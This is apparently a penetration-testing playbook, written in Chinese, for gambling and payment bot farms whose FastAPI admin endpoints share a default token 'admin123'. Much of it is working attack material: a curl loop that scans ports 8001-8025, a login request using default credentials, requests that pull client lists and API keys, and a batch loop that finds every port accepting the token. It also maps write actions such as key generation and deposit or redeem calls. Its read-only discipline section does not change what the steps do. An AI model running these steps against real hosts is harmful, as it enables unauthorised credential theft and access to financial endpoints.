# 博彩/支付 bot 农场 FastAPI 管理端通用默认口令（admin123 / X-Admin-Token）

## 0. 结论
同主机上成组运行的自动化 bot（福彩/支付/代付类，8001-8025 高位端口，FastAPI 风格 JSON 信封
`{success, message, data}`）把管理端鉴权简化成单一请求头 `X-Admin-Token`，且多实例共用默认值
`admin123`。无需任何账号即可：

- 读全量客户端账号名单（`GET /admin/clients`）
- 读单个客户端的 API key（`GET /admin/client-keys/{client}`）
- （权限上）用管理 token 生成/吊销 API key、查看客户端口令、直接调用 deposit / redeem 等资金类端点

另有一类实例（如 Pandamaster）保留 `POST /admin/login`，`admin/admin123` 登录成功并**直接回显**
`admin_token=admin123`。

## 1. 前置条件
1. 能访问 bot 主机的高位端口区间（本例裸 IP，无 CDN/WAF，8001-8025）。
2. 主机地址来源：上位管理后台 admin bundle 里 connect-bot 的 `botBaseUrl` 配置最为直接；
   也可通过同 C 段端口扫描（8001-8100 常见）发现。
3. 执行机有系统代理时，所有请求必须 `--noproxy '*'`（或 requests `trust_env=False`），
   否则代理侧返回会被误判成 403/502。

## 2. 识别 bot 管理端
```bash
for p in $(seq 8001 8025); do
  code=$(curl -s -o /dev/null -w '%{http_code}' -m 3 --noproxy '*' http://<BOT_HOST>:$p/docs)
  [ "$code" = "200" ] && echo "$p /docs open (FastAPI)"
done
```
`/docs`、`/openapi.json` 200 且 JSON 结构一致 → 同一套 bot 代码的多实例部署。

## 3. 拿管理 token（两条路径）

### 3.1 带 /admin/login 的实例
```http
POST /admin/login HTTP/1.1
Host: <BOT_HOST>:8025
Content-Type: application/json

{"username":"admin","password":"admin123"}
```
响应（判据）：
```json
HTTP/1.1 200 OK
{"success":true,"message":"...","data":{"admin_token":"admin123"}}
```
对照：空 body 或错误口令**不返回** `data.admin_token`，据此排除「任何请求都 200」的假阳性。

### 3.2 不带 login 的实例
直接使用固定头：`X-Admin-Token: admin123`。

## 4. 只读取证（三步，全匿名）

### 4.1 客户端名单
```http
GET /admin/clients HTTP/1.1
Host: <BOT_HOST>:8007
X-Admin-Token: admin123
```
```json
{"success":true,"message":"Clients retrieved",
 "data":{"clients":["client-A","client-B","client-C", "..."]}}
```
> 实测返回 13 个客户端账号名（真实客户名已脱敏）。同一 token 在
> 8009/8010/8012/8014/8016/8017/8018/8019/8020/8021/8022/8023/8024/8025
> 的同一路径同样 200 —— 共 15 个以上实例共用该默认口令。

### 4.2 客户端 API key
```http
GET /admin/client-keys/client-A HTTP/1.1
Host: <BOT_HOST>:8007
X-Admin-Token: admin123
```
```json
{"success":true,"message":"Keys retrieved",
 "data":{"keys":{"key_xxxxxxxx":{"key":"<REDACTED>","active":true}}}}
```

### 4.3 批量判定哪些端口吃这套口令
```bash
for p in $(seq 8001 8025); do
  code=$(curl -s -o /dev/null -w '%{http_code}' -m 3 --noproxy '*' \
    -H 'X-Admin-Token: admin123' http://<BOT_HOST>:$p/admin/clients)
  echo "$p -> $code"
done
```

## 5. 否证与边界（必须一起看，否则会误判）

| 现象 | 含义 |
|---|---|
| 某些端口（8003、8006）admin123 返回 **403** | 这些实例用**另一套头**（X-Streamlit-Token 一类），不是统一放行；换头名重试 |
| 8007 拿到的 client key 打 8003/8006 `POST /search-user` 返回 **403** | client key 仅对该 bot 有效，不跨实例复用 |
| 端口 200 但返回 HTML | 不是 FastAPI 管理端，先看 /docs / /openapi.json |
| 代理环境下全 403/502 | 未加 `--noproxy '*'`，出口被改 |

## 6. 命中后的权限面（按接口语义，写操作未在本轮执行）
- `POST /admin/...`：生成 / 吊销客户端 API key
- `GET /admin/clients` `/admin/client-keys/{client}`：客户端名单与凭据
- 客户端视角：`deposit` / `redeem` 等资金类端点（**写操作，需另行授权**）

## 7. 纪律
只读探测止于 `/admin/clients`、`/admin/client-keys/*`。
任何生成/吊销凭据、deposit/redeem、口令变更都属写操作，必须另有明确授权；
所有凭据（api key、token）入库前脱敏为 `<REDACTED>`。
